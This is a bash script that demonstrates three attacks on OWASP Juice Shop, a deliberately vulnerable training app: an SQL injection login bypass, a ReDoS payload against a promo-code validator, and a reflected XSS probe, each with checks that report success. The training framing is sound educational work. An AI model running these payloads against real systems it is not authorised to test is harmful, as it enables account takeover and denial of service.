#!/usr/bin/env bash
# demo.sh – Automated demonstration of three OWASP Top 10 vulnerabilities
# Usage: ./demo.sh [base-url]
# Default base URL: http://localhost:3000

set -euo pipefail

BASE_URL="${1:-http://localhost:3000}"

echo "============================================================"
echo " Juice Shop – Live Vulnerability Demonstration"
echo " Target: $BASE_URL"
echo "============================================================"
echo

# ---------------------------------------------------------------------------
# 1. SQL Injection – Login Bypass (A03:2021 Injection)
# ---------------------------------------------------------------------------
echo "[1/3] SQL Injection – Login Bypass"
echo "----------------------------------------"
echo "Payload: email = ' OR 1=1 --"
echo

RESPONSE=$(curl -s -w "\nHTTP_CODE:%{http_code}" \
  -X POST "$BASE_URL/rest/user/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"'\'' OR 1=1 --","password":"anything"}')

HTTP_CODE=$(echo "$RESPONSE" | grep -o 'HTTP_CODE:[0-9]*' | cut -d: -f2)
BODY=$(echo "$RESPONSE" | sed '/HTTP_CODE:/d')

if [[ "$HTTP_CODE" == "200" ]] && echo "$BODY" | grep -q "authentication"; then
  echo "SUCCESS: Authenticated without valid credentials"
  echo "Response snippet:"
  echo "$BODY" | python3 -m json.tool 2>/dev/null | head -20 || echo "$BODY" | head -c 400
else
  echo "FAILED or unexpected response (HTTP $HTTP_CODE)"
  echo "$BODY" | head -c 300
fi

echo
echo "--------------------------------------------------------"
echo

# ---------------------------------------------------------------------------
# 2. ReDoS – Regular Expression Denial of Service
# ---------------------------------------------------------------------------
echo "[2/3] ReDoS – Promo Code Validator"
echo "----------------------------------------"
echo "Endpoint: /api/promo/validate (custom route)"
echo "Payload: long string of 'a's that triggers catastrophic backtracking"
echo

# Generate a payload that causes backtracking (e.g. 25 a's followed by b)
REDOS_PAYLOAD=$(printf 'a%.0s' {1..25})b

echo "Sending payload (this may take a few seconds if vulnerable)..."
START=$(date +%s%N)
RESPONSE=$(curl -s -w "\nHTTP_CODE:%{http_code}" \
  -m 15 \
  "$BASE_URL/api/promo/validate?code=$REDOS_PAYLOAD" || true)
END=$(date +%s%N)
ELAPSED=$(( (END - START) / 1000000 ))

HTTP_CODE=$(echo "$RESPONSE" | grep -o 'HTTP_CODE:[0-9]*' | cut -d: -f2 || echo "timeout")
BODY=$(echo "$RESPONSE" | sed '/HTTP_CODE:/d')

echo "Elapsed time: ${ELAPSED} ms"
if [[ "$ELAPSED" -gt 2000 ]] || [[ "$HTTP_CODE" == "timeout" ]]; then
  echo "SUCCESS: Request was slow or timed out – ReDoS confirmed"
else
  echo "Response (HTTP $HTTP_CODE):"
  echo "$BODY" | head -c 200
  echo
  echo "(If the regex was fixed, this would be fast)"
fi

echo
echo "--------------------------------------------------------"
echo

# ---------------------------------------------------------------------------
# 3. Cross-Site Scripting (XSS)
# ---------------------------------------------------------------------------
echo "[3/3] Reflected XSS – Product Search"
echo "----------------------------------------"
echo "Endpoint: /rest/products/search"
echo "Payload: <script>alert('XSS')</script>"
echo

XSS_PAYLOAD="%3Cscript%3Ealert('XSS')%3C/script%3E"
RESPONSE=$(curl -s -w "\nHTTP_CODE:%{http_code}" \
  "$BASE_URL/rest/products/search?q=$XSS_PAYLOAD")

HTTP_CODE=$(echo "$RESPONSE" | grep -o 'HTTP_CODE:[0-9]*' | cut -d: -f2)
BODY=$(echo "$RESPONSE" | sed '/HTTP_CODE:/d')

if echo "$BODY" | grep -q "<script>alert"; then
  echo "SUCCESS: XSS payload reflected unescaped in response"
  echo "Snippet:"
  echo "$BODY" | grep -o '<script>.*</script>' | head -1 || echo "$BODY" | head -c 300
else
  echo "Response (HTTP $HTTP_CODE):"
  echo "$BODY" | head -c 400
  echo
  echo "(Payload may be encoded or the endpoint changed)"
fi

echo
echo "============================================================"
echo " Demonstration complete."
echo " Review the output above for each vulnerability."
echo "============================================================"
